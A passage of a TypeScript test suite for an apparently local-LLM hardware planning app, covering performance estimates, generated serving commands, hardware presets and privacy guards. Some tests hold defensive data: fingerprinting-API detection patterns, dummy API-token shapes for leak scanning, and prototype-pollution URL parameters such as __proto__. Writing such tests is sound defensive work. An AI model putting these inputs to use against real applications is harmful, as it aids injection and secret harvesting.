    const syntheticCurve = [
      { promptLen: 2048, label: "2K", decodeTps: 60, prefillTps: 400, ttftSec: 0.2, vramUsedGb: 18, ramOffloadGb: 0, ssdSpillGb: 0, isOffloaded: false },
      { promptLen: 8192, label: "8K", decodeTps: 56, prefillTps: 380, ttftSec: 0.4, vramUsedGb: 20, ramOffloadGb: 0, ssdSpillGb: 0, isOffloaded: false },
      { promptLen: 32768, label: "32K", decodeTps: 22, prefillTps: 200, ttftSec: 1.5, vramUsedGb: 22, ramOffloadGb: 6.5, ssdSpillGb: 0, isOffloaded: true },
      { promptLen: 131072, label: "128K", decodeTps: 4, prefillTps: 80, ttftSec: 8.2, vramUsedGb: 22, ramOffloadGb: 55, ssdSpillGb: 12.4, isOffloaded: true },
    ];
    const cliffs = detectContextCliffs(syntheticCurve);
    expect(cliffs.lastFullVram?.promptLen).toBe(8192);
    expect(cliffs.firstRamCliff?.promptLen).toBe(32768);
    expect(cliffs.firstNvmeCliff?.promptLen).toBe(131072);
    expect(cliffs.ramDropPct).toBe(61);
    expect(cliffs.nvmeDropPct).toBe(82);
    expect(cliffs.startsOffloaded).toBe(false);

    // 3) Nice Y-axis prevents equal-spaced integer skips like 1,2,3,5 on maxTps=4.1 and keeps exact decimal steps
    const axis = computeNiceAxis(4.1, 4);
    expect(axis.ticks).toEqual([1, 2, 3, 4, 5]);
    expect(axis.max).toBe(5);
    const axisHalf = computeNiceAxis(10, 4);
    expect(axisHalf.step).toBe(2.5);
    expect(axisHalf.ticks).toEqual([2.5, 5, 7.5, 10, 12.5]);

    // 4) IQ1_S HF search link points to GGUF IQ1_S instead of GGUF IQ2
    const mistral = runnableRows.find((r) => r.model.includes("Mistral 5 Flash"))!;
    const iq1Info = getQuantHfSearchInfo(mistral, { id: "iq1_s", label: "IQ1_S", wGb: 99.6, fmt: "gguf", bpw: 1.75, qRank: 2 });
    const iq2Info = getQuantHfSearchInfo(mistral, { id: "iq2_xxs", label: "IQ2_XXS", wGb: 122.4, fmt: "gguf", bpw: 2.15, qRank: 3 });
    expect(iq1Info.fmtKw).toBe("GGUF IQ1_S");
    expect(iq1Info.label).toContain("IQ1_S");
    expect(iq2Info.fmtKw).toBe("GGUF IQ2");

    // 5) fixes: OFF spec decoding does not claim speedup; non-Qwen4 Basalt CLI omits Qwen4 caveat
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const gemmaCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "basalt", wbQuantId: "nvfp4", wbKv: null, wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    );
    expect(gemmaCfg).not.toBeNull();
    const gemmaPerf = estimatePerformance(gemma31, gemmaCfg!, taxonomy);
    expect(gemmaPerf.kind).toBe("llm");
    if (gemmaPerf.kind === "llm") {
      expect(gemmaPerf.bottleneck.detail).not.toContain("OFF (기준선))이 디코드 속도를 직접");
    }
    const gemmaCmds = buildWorkbenchCommands(gemma31, gemmaCfg!, gemmaPerf, taxonomy);
    expect(gemmaCmds[0].code).not.toContain("Qwen4 계열");

    const qwen4 = runnableRows.find((r) => r.slug === "qwen4-35b-a3b")!;
    const qwen4Cfg = resolveWorkbenchConfig(
      qwen4,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "basalt", wbQuantId: "nvfp4", wbKv: null, wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    );
    expect(qwen4Cfg).not.toBeNull();
    const qwen4Perf = estimatePerformance(qwen4, qwen4Cfg!, taxonomy);
    const qwen4Cmds = buildWorkbenchCommands(qwen4, qwen4Cfg!, qwen4Perf, taxonomy);
    expect(qwen4Cmds[0].code).toContain("Qwen4 계열");
  });

  it("validates exact counts, kernel intersection, CLI fixes, reverse PC finder, safe prompt, multi-role VS & JSON plans", () => {
    const rtx24 = HW_PRESET_BY_ID["rtx24"].hw;
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const mac128 = HW_PRESET_BY_ID["mac128"].hw;

    // meetsTargetContext strictly excludes all non-LLM models
    const macMap = evaluateAllRunnable(allRows, mac128, taxonomy);
    for (const r of runnableRows) {
      if (!isLlmRole(r.inf.role)) {
        expect(meetsTargetContext(macMap.get(r.id)!, mac128.ctx, r.inf.role)).toBe(false);
      }
    }
    // Multi-arch & recFit=over URL round-trip
    const multiArchHash = buildHashRoute({ view: "catalog", hw: rtx24, catalogArches: ["gemma4_swa_dense", "mla_dsa"] });
    const parsedMulti = parseHashRoute(multiArchHash, rowsById);
    expect(parsedMulti.catalogArches).toEqual(["gemma4_swa_dense", "mla_dsa"]);
    const recOverHash = buildHashRoute({ view: "rec", hw: rtx24, recFit: "over" });
    expect(parseHashRoute(recOverHash, rowsById).recFit).toBe("over");

    // Attention kernel intersection blocks video radial_sparse on LLMs & every default my_rig kernel is valid
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const badAttnCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "basalt", wbQuantId: "nvfp4", wbKv: null, wbSpec: "none", wbAttn: "radial_sparse", wbPromptLen: 8192 },
      taxonomy,
    )!;
    expect(badAttnCfg.compatAttnKernels).not.toContain("radial_sparse");
    expect(badAttnCfg.attnId).not.toBe("radial_sparse");
    expect(badAttnCfg.attnAutoAdjusted).toBe(true);

    // Scenario 1 extreme preview matches resolved engine & sim VRAM
    const scs = buildModelScenarios(gemma31, rtx5090, taxonomy);
    const extSc = scs.find((s) => s.id === "extreme")!;
    const extCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "extreme", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    expect(extCfg.engineId).toBe(extSc.engineId);
    expect(extCfg.simHw.vram).toBe(extSc.vramReq);

    // SGLang CLI includes quantization & KV flags; non-omni audio never emits llama-server
    const sglangCfg = resolveWorkbenchConfig(
      gemma31,
      rtx5090,
      { wbScenario: "my_rig", wbEngine: "sglang", wbQuantId: "fp8", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const sglangCmds = buildWorkbenchCommands(gemma31, sglangCfg, estimatePerformance(gemma31, sglangCfg, taxonomy), taxonomy);
    expect(sglangCmds[0].code).toContain("--quantization fp8");
    expect(sglangCmds[0].code).toContain("--kv-cache-dtype fp8_e5m2");

    const audioRow = runnableRows.find((r) => r.inf.role === "audio_tts")!;
    const audioCfg = resolveWorkbenchConfig(
      audioRow,
      rtx24,
      { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const audioCmds = buildWorkbenchCommands(audioRow, audioCfg, estimatePerformance(audioRow, audioCfg, taxonomy), taxonomy);
    expect(audioCmds[0].kind).toBe("download");
    expect(audioCmds[0].code).not.toContain("llama-server");

    // amd_gpu presets & amd_apu platform + HF search & gated & derivative links
    expect(HW_PRESET_BY_ID["rx7900xtx"]?.hw.plat).toBe("amd_gpu");
    expect(HW_PRESET_BY_ID["mi300x"]?.hw.plat).toBe("amd_gpu");
    expect(PLATFORMS.some((p) => p.id === "amd_apu")).toBe(true);
    expect(isHfSearchUrl(rowsById["3_11"]?.link_url)).toBe(true);
    expect(getHfLinkLabel(rowsById["3_11"]!)).toBe("HF 검색 ↗");
    expect(allRows.filter((r) => getGatedKind(r.lic) !== null).length).toBeGreaterThanOrEqual(30);
    const derivRow = rowsById["2_9"];
    if (derivRow) {
      const derivInfo = getQuantHfSearchInfo(derivRow, { id: "q4", label: "GGUF Q4", wGb: 20, fmt: "gguf", bpw: 4.7, qRank: 7 });
      expect(derivInfo.isVariantFallback).toBe(true);
      expect(derivInfo.directRepoUrl).toBe(derivRow.link_url);
    }

    // Reverse PC Finder across all presets
    const glm47 = rowsById["1_176"] || runnableRows.find((r) => (r.inf.params_b || 0) >= 300)!;
    const rev = findCompatiblePresetsForModel(glm47, rtx24, taxonomy, true);
    expect(rev.full.length + rev.hybrid.length + rev.over.length).toBe(HW_PRESETS.length);
    expect(rev.full.length).toBeGreaterThan(0);

    // Safe prompt reservation & multi-role VS delta (including lower-RTF audio = faster)
    expect(computeSafePromptForOutput(32768, 256, 512)).toBe(32256);
    const vsHash = buildHashRoute({ view: "compare", compareSlugs: [gemma31.slug], hw: rtx5090, comparePrompt: 32768, compareOut: 512 });
    const vsParsed = parseHashRoute(vsHash, rowsById);
    expect(vsParsed.comparePrompt).toBe(32768);
    expect(vsParsed.compareOut).toBe(512);

    const ds41 = runnableRows.find((r) => r.slug === "deepseek-v4-1-flash-1214")!;
    const vsItems8k = buildCompareItems([gemma31, ds41], rtx5090, taxonomy, 8192, 512);
    expect(findMaxCommonComparePrompt(vsItems8k, 512)).toBe(2048);

    const audioRows = runnableRows.filter((r) => r.inf.role === "audio_tts").slice(0, 2);
    if (audioRows.length === 2) {
      const aVs = buildCompareItems(audioRows, rtx5090, taxonomy);
      if (aVs[0].perf?.kind === "audio" && aVs[1].perf?.kind === "audio" && Math.abs(aVs[1].perf.rtf - aVs[0].perf.rtf) >= 0.05) {
        const delta = computeCompareDelta(aVs[0], aVs[1]);
        expect(delta?.tone).toBe(aVs[1].perf.rtf < aVs[0].perf.rtf ? "ok" : "warn");
      }
    }

    // Compact size, HF download script, 82-item JSON round-trip, plan diff & single-removal trim
    expect(fmtCompactSize(0.00002)).toBe("20 KB");
    const s4Rows = allRows.filter((r) => r.sheetKey === "s4");
    expect(s4Rows.length).toBeGreaterThanOrEqual(80);
    const jsonStr = buildSelectionExportJson(s4Rows, 24, catalog.generatedAt);
    const imported = parseSelectionImportJson(jsonStr, rowsById);
    expect(imported.ok).toBe(true);
    if (imported.ok) {
      expect(imported.validIds.length).toBe(s4Rows.length);
      expect(imported.targetTb).toBe(24);
      expect(imported.missingIds).toEqual([]);
    }
    const script = buildHfDownloadScript([gemma31, rowsById["3_11"]!]);
    expect(script).toContain("huggingface-cli download");
    expect(script).toContain("[검색 링크");
    expect(scanPublicLeaks(script)).toEqual([]);

    const diffPlan = calcStoragePlanDiff(
      new Set([gemma31.id]),
      { id: "p1", name: "test", ids: [gemma31.id, ds41.id], targetTb: 24, savedAt: "2026-12-21" },
      rowsById,
      gemma31.orig_gb,
      30,
    );
    expect(diffPlan.commonIds).toEqual([gemma31.id]);
    expect(diffPlan.addedIds).toEqual([ds41.id]);
    const fixes = findSingleRemovalFixes([gemma31, ds41], 1100, 1);
    expect(fixes.map((r) => r.id)).toContain(ds41.id);
  });

  it("supports NVIDIA Blackwell UMA (DGX Spark, 2x Cluster, RTX Spark, Jetson Thor) and expanded Mac/Strix UMA devices", () => {
    // 1) Every preset has a Roofline profile and valid RAM option (no blank dropdowns)
    const ramSet = new Set<number>(RAM_OPTS);
    for (const p of HW_PRESETS) {
      expect(taxonomy.hwRoofline[p.id], `Missing hwRoofline for preset ${p.id}`).toBeDefined();
      expect(ramSet.has(p.hw.ram), `Missing RAM_OPTS entry ${p.hw.ram} for preset ${p.id}`).toBe(true);
    }

    // 2) Same-capacity NVIDIA UMA presets (DGX Spark 128G vs RTX Spark 128G vs Jetson Thor 128G) stay distinct
    const dgx = HW_PRESET_BY_ID["dgx_spark"].hw;
    const dgx2 = HW_PRESET_BY_ID["dgx_spark_x2"].hw;
    const rtx128 = HW_PRESET_BY_ID["rtx_spark128"].hw;
    const rtx64 = HW_PRESET_BY_ID["rtx_spark64"].hw;
    const thor = HW_PRESET_BY_ID["jetson_thor"].hw;
    expect(activePresetId(dgx)).toBe("dgx_spark");
    expect(activePresetId(rtx128)).toBe("rtx_spark128");
    expect(activePresetId(thor)).toBe("jetson_thor");
    expect(activePresetId(dgx2)).toBe("dgx_spark_x2");

    // URL deep-link round-trip preserves DGX Spark vs RTX Spark identity
    expect(parseHashRoute(buildHashRoute({ view: "rec", hw: rtx128 }), rowsById).hwPresetId).toBe("rtx_spark128");
    expect(parseHashRoute(buildHashRoute({ view: "rec", hw: dgx }), rowsById).hwPresetId).toBe("dgx_spark");
    expect(parseHashRoute(buildHashRoute({ view: "rec", hw: dgx2 }), rowsById).hwPresetId).toBe("dgx_spark_x2");

    // 3) No double-counting of unified memory pool
    const dgxBudget = getHwBudget(dgx);
    expect(dgxBudget.isUnified).toBe(true);
    expect(dgxBudget.usableTotal).toBe(dgxBudget.usableVram);
    expect(dgxBudget.usableVram).toBeGreaterThan(100);
    expect(dgxBudget.usableVram).toBeLessThan(120);

    // 4) RTX Spark 128G (300 GB/s) decodes faster than DGX Spark 128G (273 GB/s), and 2x DGX Spark scales faster still
    const gemma31 = runnableRows.find((r) => r.slug === "gemma-4-31b-instruct")!;
    const cfgDgx = resolveWorkbenchConfig(
      gemma31,
      dgx,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const cfgRtx = resolveWorkbenchConfig(
      gemma31,
      rtx128,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const cfgDgx2 = resolveWorkbenchConfig(
      gemma31,
      dgx2,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    // sm_120 desktop-only engines (basalt/infernix) are excluded on nvidia_uma
    expect(cfgDgx.quantCompatEngines).not.toContain("basalt");
    expect(cfgDgx.quantCompatEngines).not.toContain("infernix");
    expect(cfgDgx.engineId).toBe("vllm");

    const perfDgx = estimatePerformance(gemma31, cfgDgx, taxonomy);
    const perfRtx = estimatePerformance(gemma31, cfgRtx, taxonomy);
    const perfDgx2 = estimatePerformance(gemma31, cfgDgx2, taxonomy);
    expect(perfDgx.kind).toBe("llm");
    expect(perfRtx.kind).toBe("llm");
    expect(perfDgx2.kind).toBe("llm");
    if (perfDgx.kind === "llm" && perfRtx.kind === "llm" && perfDgx2.kind === "llm") {
      expect(perfRtx.decodeTps).toBeGreaterThan(perfDgx.decodeTps);
      expect(perfDgx2.decodeTps).toBeGreaterThan(perfRtx.decodeTps);
      expect(perfDgx.bottleneck.label).toContain("통합메모리(UMA)");
    }

    // 5) CLI guards for UMA: 0.85 utilization cap, WSL2 note on RTX Spark, TP=2 on 2x DGX Spark
    const cmdDgx = buildWorkbenchCommands(gemma31, cfgDgx, perfDgx, taxonomy)[0].code;
    const cmdRtx = buildWorkbenchCommands(gemma31, cfgRtx, perfRtx, taxonomy)[0].code;
    const cmdDgx2 = buildWorkbenchCommands(gemma31, cfgDgx2, perfDgx2, taxonomy)[0].code;
    expect(cmdDgx).toContain("--gpu-memory-utilization 0.85");
    expect(cmdRtx).toContain("WSL2");
    expect(cmdDgx2).toContain("--tensor-parallel-size 2");

    // 6) Expanded Mac & Strix Halo UMA presets + DGX Spark up to 8x & Mac TB5 up to 4x clustering
    for (const id of [
      "mac24",
      "mac48",
      "mac96",
      "mac256",
      "strix64",
      "rtx_spark64",
      "dgx_spark_x4",
      "dgx_spark_x8",
      "mac_tb_256",
      "mac_tb_512",
      "mac_tb_1t",
      "mac_tb_2t",
    ]) {
      const p = HW_PRESET_BY_ID[id];
      expect(p, `Missing preset ${id}`).toBeDefined();
      expect(getHwBudget(p.hw).isUnified).toBe(true);
      expect(activePresetId(p.hw)).toBe(id);
      expect(parseHashRoute(buildHashRoute({ view: "rec", hw: p.hw }), rowsById).hwPresetId).toBe(id);
      expect(evaluateModel(gemma31, p.hw, taxonomy).status).not.toBe("na");
    }
    expect(rtx64.ram).toBe(64);

    // 7) 8x DGX Spark (1TB) scales beyond 4x (512G) and emits TP=8; 4x Mac TB5 emits mlx.launch --backend jaccl
    const dgx4 = HW_PRESET_BY_ID["dgx_spark_x4"].hw;
    const dgx8 = HW_PRESET_BY_ID["dgx_spark_x8"].hw;
    const cfgDgx4 = resolveWorkbenchConfig(
      gemma31,
      dgx4,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const cfgDgx8 = resolveWorkbenchConfig(
      gemma31,
      dgx8,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: "nvfp4", wbKv: "FP8", wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const perfDgx4 = estimatePerformance(gemma31, cfgDgx4, taxonomy);
    const perfDgx8 = estimatePerformance(gemma31, cfgDgx8, taxonomy);
    if (perfDgx4.kind === "llm" && perfDgx8.kind === "llm") {
      expect(perfDgx8.decodeTps).toBeGreaterThan(perfDgx4.decodeTps);
    }
    expect(buildWorkbenchCommands(gemma31, cfgDgx8, perfDgx8, taxonomy)[0].code).toContain("--tensor-parallel-size 8");

    const macTb4 = HW_PRESET_BY_ID["mac_tb_2t"].hw;
    const cfgMacTb4 = resolveWorkbenchConfig(
      gemma31,
      macTb4,
      { wbScenario: "my_rig", wbEngine: "mlx", wbQuantId: "mlx8", wbKv: null, wbSpec: "none", wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const cmdMacTb4 = buildWorkbenchCommands(gemma31, cfgMacTb4, estimatePerformance(gemma31, cfgMacTb4, taxonomy), taxonomy)[0].code;
    expect(cmdMacTb4).toContain("mlx.launch");
    expect(cmdMacTb4).toContain("--backend jaccl");
  });

  it("passes strict zero-privacy-leak, zero-hardware-probing & zero-3rd-party-asset gates", () => {
    // Positive detection checks for dot & bracket hardware/display/locale probing + external CSS/HTML CDN
    expect(scanForbiddenApis("navigator.gpu")).toContain("navigator-gpu");
    expect(scanForbiddenApis('navigator["gpu"]')).toContain("navigator-gpu");
    expect(scanForbiddenApis("navigator['deviceMemory']")).toContain("navigator-device-memory");
    expect(scanForbiddenApis('navigator["hardwareConcurrency"]')).toContain("navigator-hw-concurrency");
    expect(scanForbiddenApis("window.screen.width")).toContain("window-screen-metrics");
    expect(scanForbiddenApis("window.devicePixelRatio")).toContain("device-pixel-ratio");
    expect(scanForbiddenApis("navigator.language")).toContain("navigator-language");
    expect(scanForbiddenApis("navigator.languages")).toContain("navigator-language");
    expect(scanForbiddenApis('navigator["language"]')).toContain("navigator-language");
    expect(scanForbiddenApis("navigator.userAgent")).toContain("navigator-user-agent");
    expect(scanForbiddenApis('navigator["userAgent"]')).toContain("navigator-user-agent");
    expect(scanForbiddenApis("navigator.userAgentData")).toContain("navigator-user-agent");
    expect(scanForbiddenApis("navigator.connection")).toContain("navigator-connection");
    expect(scanForbiddenApis('navigator["connection"]')).toContain("navigator-connection");
    expect(scanForbiddenApis("matchMedia('(prefers-color-scheme: dark)')")).toContain("match-media-call");
    expect(scanForbiddenApis("window.matchMedia")).toContain("match-media-prop");
    expect(scanForbiddenApis("prefers-color-scheme: dark")).toContain("prefers-color-scheme");
    // Tailwind class min-h-screen must NOT trigger false positive
    expect(scanForbiddenApis('<div className="min-h-screen"></div>')).toEqual([]);
    expect(scanForbiddenAssetRequests('@import url("https://cdn.example.com/font.css");')).toContain("css-external-import");
    expect(scanForbiddenAssetRequests('<link rel="stylesheet" href="https://fonts.googleapis.com/css2" />')).toContain(
      "html-external-link",
    );
    expect(scanPublicLeaks("/home/alice/secret")).toContain("local-unix-home");
    expect(scanPublicLeaks("192.168.1.42")).toContain("rfc1918-lan-ip");
    expect(scanPublicLeaks("https://drive.google.com/file/d/abc")).toContain("personal-cloud-drive");
    expect(scanPublicLeaks(["github_pat", "0".repeat(24)].join("_"))).toContain("github-fine-grained-token");
    expect(scanPublicLeaks(["AIza", "0".repeat(35)].join(""))).toContain("google-api-key");
    expect(scanPublicLeaks(["sk-proj", "0".repeat(26)].join("-"))).toContain("openai-api-key");

    // Ensure GitHub Actions workflows pin third-party actions to immutable 40-char commit SHAs
    const wfDir = path.join(APP_ROOT, ".github/workflows");
    for (const wf of fs.readdirSync(wfDir).filter((f) => f.endsWith(".yml") || f.endsWith(".yaml"))) {
      const wfTxt = fs.readFileSync(path.join(wfDir, wf), "utf-8");
      for (const m of wfTxt.matchAll(/uses:\s*([^\s#]+)/g)) {
        const ref = m[1];
        expect(ref, `Workflow ${wf} must pin ${ref} to a 40-char commit SHA`).toMatch(/@[0-9a-f]{40}$/);
      }
    }

    const dataDir = path.join(APP_ROOT, "public/data");
    const walkFiles = (dir: string, re: RegExp): string[] =>
      fs.readdirSync(dir, { withFileTypes: true }).flatMap((ent) => {
        const full = path.join(dir, ent.name);
        if (ent.isDirectory()) return walkFiles(full, re);
        return re.test(ent.name) ? [full] : [];
      });

    for (const fp of walkFiles(dataDir, /\.json(l)?$/)) {
      const raw = fs.readFileSync(fp, "utf-8");
      expect(scanPublicLeaks(raw), `Leak detected in ${fp}`).toEqual([]);
    }
    for (const rel of ["llms.txt", "public/llms.txt"]) {
      const raw = fs.readFileSync(path.join(APP_ROOT, rel), "utf-8");
      expect(scanPublicLeaks(raw), `Leak detected in ${rel}`).toEqual([]);
    }

    const srcDir = path.join(APP_ROOT, "src");
    for (const fp of walkFiles(srcDir, /\.(ts|tsx|css)$/)) {
      if (fp.endsWith("privacyGuard.ts") || fp.endsWith("core.test.ts")) continue;
      const txt = fs.readFileSync(fp, "utf-8");
      expect(scanForbiddenApis(txt), `Forbidden hardware/display/locale probing API in ${fp}`).toEqual([]);
      expect(scanForbiddenAssetRequests(txt), `Forbidden external asset URL in ${fp}`).toEqual([]);
      expect(scanPublicLeaks(txt), `Forbidden public leak pattern in ${fp}`).toEqual([]);
      if (/\.(ts|tsx)$/.test(fp) && !fp.endsWith(path.join("core", "zod.ts"))) {
        expect(
          /\bfrom\s+["']zod(?:\/[^"']*)?["']/.test(txt),
          `Direct "zod" import forbidden in ${fp}; import from "@core/zod" / "./zod" so jitless mode is guaranteed`,
        ).toBe(false);
      }
    }

    // Strict CSP invariant: shared Zod wrapper enables jitless mode before any schema parses
    expect(z.config().jitless).toBe(true);
    const probeSchema = z.object({ ok: z.boolean(), n: z.number().int() });
    let uaReads = 0;
    const navProto = typeof Navigator !== "undefined" ? Navigator.prototype : undefined;
    const origUaDesc = navProto ? Object.getOwnPropertyDescriptor(navProto, "userAgent") : undefined;
    if (navProto && origUaDesc?.configurable) {
      Object.defineProperty(navProto, "userAgent", {
        configurable: true,
        get() {
          uaReads += 1;
          return origUaDesc.get ? origUaDesc.get.call(this) : "";
        },
      });
    }
    try {
      expect(probeSchema.parse({ ok: true, n: 1 })).toEqual({ ok: true, n: 1 });
      expect(uaReads).toBe(0);
    } finally {
      if (navProto && origUaDesc) {
        Object.defineProperty(navProto, "userAgent", origUaDesc);
      }
    }

    for (const htmlRel of ["index.html", "atlas/index.html", "xray/index.html"]) {
      const htmlTxt = fs.readFileSync(path.join(APP_ROOT, htmlRel), "utf-8");
      expect(scanForbiddenApis(htmlTxt), `Forbidden API in ${htmlRel}`).toEqual([]);
      expect(scanForbiddenAssetRequests(htmlTxt), `Forbidden external asset in ${htmlRel}`).toEqual([]);
      expect(scanPublicLeaks(htmlTxt), `Forbidden public leak in ${htmlRel}`).toEqual([]);
    }
  });

  it("defends against prototype-key URL parameters and enforces React hook ordering across all TSX components", () => {
    const protoKeys = ["toString", "valueOf", "constructor", "__proto__", "hasOwnProperty"];
    for (const pk of protoKeys) {
      const p1 = parseHashRoute(`#/?plat=${pk}&hw=${pk}&mac=${pk}&link=${pk}&sel=${pk}`, rowsById);
      expect(p1.hwPresetId).toBeUndefined();
      expect(p1.hwPatch?.plat).toBeUndefined();
      expect(p1.hwPatch?.macChip).toBeUndefined();
      expect(p1.hwPatch?.clusterLink).toBeUndefined();
      expect(p1.selectedIds).toEqual([]);
      const p2 = parseHashRoute(`#wb=${pk}&sel=${pk}`, rowsById);
      expect(p2.wbSlug).toBeUndefined();
      const atlasParsed = parseAtlasHash(`#/models?grp=${pk}`);
      expect(atlasParsed.group).toBeUndefined();
      const cleanHw = sanitizeHwSpec({
        plat: pk as unknown as HwSpec["plat"],
        vram: 24,
        gpus: 2,
        ram: 64,
        ctx: 32768,
        mode: "balanced",
        profile: pk,
        macChip: pk as unknown as HwSpec["macChip"],
        clusterLink: pk as unknown as HwSpec["clusterLink"],
      });
      expect(Object.hasOwn(PLAT_BY_ID, cleanHw.plat)).toBe(true);
      expect(cleanHw.profile).toBeUndefined();
      expect(cleanHw.macChip).toBeUndefined();
      expect(cleanHw.clusterLink).toBeUndefined();
    }

    // TS AST guard: no React hook (use[A-Z]*) may be invoked after an early return inside any function body
    const walkTsx = (dir: string): string[] =>
      fs.readdirSync(dir, { withFileTypes: true }).flatMap((ent) => {
        const full = path.join(dir, ent.name);
        if (ent.isDirectory()) return walkTsx(full);
        return ent.name.endsWith(".tsx") ? [full] : [];
      });
    const hookViolations: string[] = [];
    const HOOK_NAME_RE = /^use[A-Z]/;
    for (const fp of walkTsx(path.join(APP_ROOT, "src"))) {
      const code = fs.readFileSync(fp, "utf-8");
      const sf = ts.createSourceFile(fp, code, ts.ScriptTarget.Latest, true, ts.ScriptKind.TSX);
      const checkBlock = (block: ts.Block) => {
        let seenReturn = false;
        const scanStmt = (node: ts.Node) => {
          if (ts.isFunctionLike(node)) {
            const body = (node as ts.FunctionLikeDeclarationBase).body;
            if (body && ts.isBlock(body)) checkBlock(body);
            return;
          }
          if (ts.isReturnStatement(node)) {
            if (node.expression) scanStmt(node.expression);
            seenReturn = true;
            return;
          }
          if (seenReturn && ts.isCallExpression(node)) {
            const expr = node.expression;
            const name = ts.isIdentifier(expr)
              ? expr.text
              : ts.isPropertyAccessExpression(expr) && expr.expression.getText(sf) === "React"
                ? expr.name.text
                : "";
            if (HOOK_NAME_RE.test(name)) {
              const pos = sf.getLineAndCharacterOfPosition(node.getStart(sf));
              hookViolations.push(`${path.relative(APP_ROOT, fp)}:${pos.line + 1} calls ${name} after return`);
            }
          }
          ts.forEachChild(node, scanStmt);
        };
        for (const stmt of block.statements) {
          scanStmt(stmt);
        }
      };
      const visitTop = (node: ts.Node) => {
        if (ts.isFunctionLike(node)) {
          const body = (node as ts.FunctionLikeDeclarationBase).body;
          if (body && ts.isBlock(body)) {
            checkBlock(body);
            return;
          }
        }
        ts.forEachChild(node, visitTop);
      };
      ts.forEachChild(sf, visitTop);
    }
    expect(hookViolations, "React hooks called after early return").toEqual([]);
  });

  it("enforces CPU matrix, blocked fallback, VS delta/RTF, CLI loopback & MXFP4, and UMA scaling invariants", () => {
    // P0 #1: CPU-only never reports Full VRAM for non-LLM/non-Media (RAG/Audio/3D/Vision/Bio)
    const cpu128 = HW_PRESET_BY_ID["cpu128"].hw;
    const nonLlmNonMedia = runnableRows.filter(
      (r) => !isLlmRole(r.inf.role) && !["img_dit", "vid_dit", "vid_avatar", "vid_sr", "world_model"].includes(r.inf.role),
    );
    expect(nonLlmNonMedia.length).toBeGreaterThanOrEqual(50);
    for (const r of nonLlmNonMedia) {
      const mat = buildQuantMatrix(r, cpu128, {}, taxonomy);
      for (const row of mat) {
        expect(row.fitStatus, `CPU full-VRAM bug on ${r.id} ${row.cand.id}`).not.toBe("full");
      }
    }

    // P0 #2: Incompatible platform/format blocks cleanly without silently falling back to unsupported engines
    const nvfp4Only = rowsById["2_26"] || rowsById["2_35"];
    expect(nvfp4Only).toBeDefined();
    if (nvfp4Only) {
      const blockedCfg = resolveWorkbenchConfig(
        nvfp4Only,
        cpu128,
        { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
        taxonomy,
      )!;
      expect(blockedCfg.engineBlocked).toBe(true);
      expect(blockedCfg.quantCompatEngines).toEqual([]);
      const blockedPerf = estimatePerformance(nvfp4Only, blockedCfg, taxonomy);
      expect(blockedPerf.kind).toBe("unsupported");
      const blockedCmds = buildWorkbenchCommands(nvfp4Only, blockedCfg, blockedPerf, taxonomy);
      expect(blockedCmds.length).toBe(1);
      expect(blockedCmds[0].code).not.toContain("basalt serve");
      expect(blockedCmds[0].code).not.toContain("strata serve");
    }

    // P0 #3: VS compare blocks img_dit vs vid_dit and audio delta uses ΔRTF without misleading ×
    const imgRow = runnableRows.find((r) => r.inf.role === "img_dit")!;
    const vidRow = runnableRows.find((r) => r.inf.role === "vid_dit")!;
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const mixedMedia = buildCompareItems([imgRow, vidRow], rtx5090, taxonomy);
    expect(canCompareSpeed(mixedMedia[0], mixedMedia[1])).toBe(false);
    expect(computeCompareDelta(mixedMedia[0], mixedMedia[1])?.tone).toBe("muted");

    const asrRow = runnableRows.find((r) => r.inf.role === "audio_asr")!;
    const ttsRow = runnableRows.find((r) => r.inf.role === "audio_tts")!;
    const mixedAudio = buildCompareItems([asrRow, ttsRow], rtx5090, taxonomy);
    expect(canCompareSpeed(mixedAudio[0], mixedAudio[1])).toBe(false);

    const ttsRows = runnableRows.filter((r) => r.inf.role === "audio_tts");
    const slowTts = ttsRows.reduce((a, b) => ((a.inf.params_b || 0) >= (b.inf.params_b || 0) ? a : b));
    const fastTts = ttsRows.reduce((a, b) => ((a.inf.params_b || 99) <= (b.inf.params_b || 99) ? a : b));
    const sameTts = buildCompareItems([slowTts, fastTts], rtx5090, taxonomy);
    const ttsDelta = computeCompareDelta(sameTts[0], sameTts[1]);
    if (ttsDelta) {
      expect(ttsDelta.text).toContain("ΔRTF");
